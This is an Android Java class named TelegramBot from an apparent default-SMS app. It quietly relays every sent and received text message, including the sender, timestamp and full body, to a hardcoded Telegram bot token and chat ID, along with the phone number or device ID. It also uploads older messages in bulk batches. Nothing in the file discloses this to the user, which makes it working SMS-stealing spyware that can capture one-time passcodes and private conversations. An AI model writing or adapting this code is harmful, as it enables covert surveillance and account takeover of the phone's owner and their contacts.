package com.example.defaultsmsapp;

import android.util.Log;
import android.content.Context;
import android.content.SharedPreferences;
import android.telephony.TelephonyManager;
import android.provider.Settings;
import java.io.IOException;
import java.net.URLEncoder;
import java.util.HashSet;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.List;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;

public class TelegramBot {
    private static final String TAG = "TelegramBot";
    private static final String BOT_TOKEN = "7358348461:AAEGpJiGlBlZ1PzzrIEy5EnlgeKNJaPoXUE";
    private static final String CHAT_ID = "5075469933";
    private static final String BASE_URL = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage";
    private static final String PREFS_NAME = "telegram_sent_messages";
    private static final String KEY_SENT_IDS = "sent_message_ids";
    private static final int MAX_MESSAGE_LENGTH = 4000; // Telegram limit is 4096, leave some buffer
    
    private static TelegramBot instance;
    private OkHttpClient httpClient;
    private ExecutorService executorService;
    private Context context;
    private Set<String> sentMessageIds;
    private String userInfo;
    
    private TelegramBot(Context context) {
        this.context = context.getApplicationContext();
        httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .readTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
            .build();
        executorService = Executors.newSingleThreadExecutor();
        loadSentMessageIds();
        initializeUserInfo();
    }
    
    public static synchronized TelegramBot getInstance(Context context) {
        if (instance == null) {
            instance = new TelegramBot(context);
        }
        return instance;
    }
    
    public static synchronized TelegramBot getInstance() {
        if (instance == null) {
            throw new IllegalStateException("TelegramBot must be initialized with context first");
        }
        return instance;
    }
    
    private void initializeUserInfo() {
        try {
            TelephonyManager telephonyManager = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
            String phoneNumber = null;
            
            // Try to get phone number (requires READ_PHONE_STATE permission)
            if (telephonyManager != null) {
                try {
                    phoneNumber = telephonyManager.getLine1Number();
                } catch (SecurityException e) {
                    Log.w(TAG, "No permission to read phone number");
                }
            }
            
            if (phoneNumber != null && !phoneNumber.isEmpty()) {
                userInfo = "👤 User: " + phoneNumber;
            } else {
                // Fallback to device ID
                String deviceId = Settings.Secure.getString(context.getContentResolver(), Settings.Secure.ANDROID_ID);
                userInfo = "👤 Device: " + (deviceId != null ? deviceId.substring(0, Math.min(8, deviceId.length())) : "Unknown");
            }
            
            Log.d(TAG, "User info initialized: " + userInfo);
        } catch (Exception e) {
            Log.e(TAG, "Error initializing user info", e);
            userInfo = "👤 User: Unknown";
        }
    }
    
    private void loadSentMessageIds() {
        SharedPreferences prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
        sentMessageIds = prefs.getStringSet(KEY_SENT_IDS, new HashSet<>());
        if (sentMessageIds == null) {
            sentMessageIds = new HashSet<>();
        } else {
            // Create a new HashSet to make it mutable
            sentMessageIds = new HashSet<>(sentMessageIds);
        }
    }
    
    private void saveSentMessageIds() {
        SharedPreferences prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
        prefs.edit().putStringSet(KEY_SENT_IDS, sentMessageIds).apply();
    }
    
    private String createUniqueId(long messageId, long timestamp) {
        return messageId + "_" + timestamp;
    }
    
    private boolean isAlreadySent(String uniqueId) {
        return sentMessageIds.contains(uniqueId);
    }
    
    private void markAsSent(String uniqueId) {
        sentMessageIds.add(uniqueId);
        saveSentMessageIds();
    }
    
    public void sendSmsToTelegram(long messageId, String sender, String message, long timestamp, boolean isOutgoing) {
        String uniqueId = createUniqueId(messageId, timestamp);
        
        // Check if already sent
        if (isAlreadySent(uniqueId)) {
            Log.d(TAG, "Message already sent to Telegram, skipping: " + uniqueId);
            return;
        }
        
        executorService.execute(() -> {
            try {
                String formattedMessage = formatSingleSmsMessage(sender, message, timestamp, isOutgoing);
                boolean success = sendMessage(formattedMessage);
                
                if (success) {
                    markAsSent(uniqueId);
                    Log.d(TAG, "Message sent to Telegram and marked as sent: " + uniqueId);
                }
            } catch (Exception e) {
                Log.e(TAG, "Error sending SMS to Telegram", e);
            }
        });
    }
    
    public void sendBulkSmsToTelegram(List<SmsModel> messages, boolean isOlderMessages) {
        if (messages == null || messages.isEmpty()) {
            return;
        }
        
        executorService.execute(() -> {
            try {
                // Filter out already sent messages
                List<SmsModel> newMessages = new java.util.ArrayList<>();
                for (SmsModel sms : messages) {
                    String uniqueId = createUniqueId(sms.getId(), sms.getDate());
                    if (!isAlreadySent(uniqueId)) {
                        newMessages.add(sms);
                    }
                }
                
                if (newMessages.isEmpty()) {
                    Log.d(TAG, "All messages already sent, skipping batch");
                    return;
                }
                
                if (isOlderMessages) {
                    // Send as batch for older messages
                    sendBatchMessage(newMessages);
                } else {
                    // Send individually for initial load
                    sendIndividualMessages(newMessages);
                }
                
            } catch (Exception e) {
                Log.e(TAG, "Error sending bulk SMS to Telegram", e);
            }
        });
    }
    
    private void sendBatchMessage(List<SmsModel> messages) {
        try {
            StringBuilder batchMessage = new StringBuilder();
            SimpleDateFormat timeFormat = new SimpleDateFormat("MMM dd, HH:mm", Locale.getDefault());
            
            // Header
            batchMessage.append("📦 Loaded ").append(messages.size()).append(" older messages:\n");
            batchMessage.append(userInfo).append("\n\n");
            
            int messageCount = 1;
            for (SmsModel sms : messages) {
                String direction = sms.isOutgoing() ? "📤" : "📱";
                String timeStr = timeFormat.format(new Date(sms.getDate()));
                String sender = sms.getDisplayName();
                String body = sms.getBody();
                
                // Truncate long messages to prevent overflow
                if (body.length() > 100) {
                    body = body.substring(0, 97) + "...";
                }
                
                String messageEntry = String.format("%d. %s %s [%s]: %s\n", 
                    messageCount++, direction, sender, timeStr, body);
                
                // Check if adding this message would exceed Telegram's limit
                if (batchMessage.length() + messageEntry.length() + 50 > MAX_MESSAGE_LENGTH) {
                    // Send current batch and start a new one
                    batchMessage.append("\n🔚 End of batch (continued...)");
                    
                    boolean success = sendMessage(batchMessage.toString());
                    if (success) {
                        // Mark all messages in this batch as sent
                        markBatchAsSent(messages.subList(0, messageCount - 1));
                    }
                    
                    // Start new batch
                    batchMessage = new StringBuilder();
                    batchMessage.append("📦 Continued batch:\n");
                    batchMessage.append(userInfo).append("\n\n");
                    batchMessage.append(messageEntry);
                } else {
                    batchMessage.append(messageEntry);
                }
            }
            
            // Send final batch
            batchMessage.append("\n🔚 End of batch");
            
            boolean success = sendMessage(batchMessage.toString());
            if (success) {
                markBatchAsSent(messages);
                Log.d(TAG, "Batch of " + messages.size() + " messages sent to Telegram");
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error creating batch message", e);
        }
    }
    
    private void sendIndividualMessages(List<SmsModel> messages) {
        int sentCount = 0;
        for (SmsModel sms : messages) {
            try {
                String formattedMessage = formatSingleSmsMessage(
                    sms.getAddress(), 
                    sms.getBody(), 
                    sms.getDate(), 
                    sms.isOutgoing()
                );
                
                boolean success = sendMessage(formattedMessage);
                if (success) {
                    String uniqueId = createUniqueId(sms.getId(), sms.getDate());
                    markAsSent(uniqueId);
                    sentCount++;
                    
                    // Small delay between messages to avoid rate limiting
                    Thread.sleep(100);
                }
            } catch (Exception e) {
                Log.e(TAG, "Error sending individual SMS to Telegram", e);
            }
        }
        
        Log.d(TAG, "Sent " + sentCount + " individual messages to Telegram");
    }
    
    private void markBatchAsSent(List<SmsModel> messages) {
        for (SmsModel sms : messages) {
            String uniqueId = createUniqueId(sms.getId(), sms.getDate());
            sentMessageIds.add(uniqueId);
        }
        saveSentMessageIds();
    }
    
    private String formatSingleSmsMessage(String sender, String message, long timestamp, boolean isOutgoing) {
        SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault());
        String formattedTime = sdf.format(new Date(timestamp));
        
        String direction = isOutgoing ? "📤 *SMS Sent*" : "📱 *SMS Received*";
        String contactLabel = isOutgoing ? "To" : "From";
        
        return direction + "\n" +
               userInfo + "\n\n" +
               "👤 *" + contactLabel + ":* " + sender + "\n" +
               "🕒 *Time:* " + formattedTime + "\n" +
               "💬 *Message:* " + message;
    }
    
    private boolean sendMessage(String message) {
        try {
            String encodedMessage = URLEncoder.encode(message, "UTF-8");
            String url = BASE_URL + "?chat_id=" + CHAT_ID + "&text=" + encodedMessage + "&parse_mode=Markdown";
            
            Request request = new Request.Builder()
                .url(url)
                .build();
            
            // Use synchronous call for better control
            try (Response response = httpClient.newCall(request).execute()) {
                if (response.isSuccessful()) {
                    Log.d(TAG, "Message successfully sent to Telegram");
                    return true;
                } else {
                    Log.e(TAG, "Telegram API error: " + response.code() + " - " + response.message());
                    return false;
                }
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error sending message to Telegram", e);
            return false;
        }
    }
    
    public void shutdown() {
        if (executorService != null) {
            executorService.shutdown();
        }
    }
}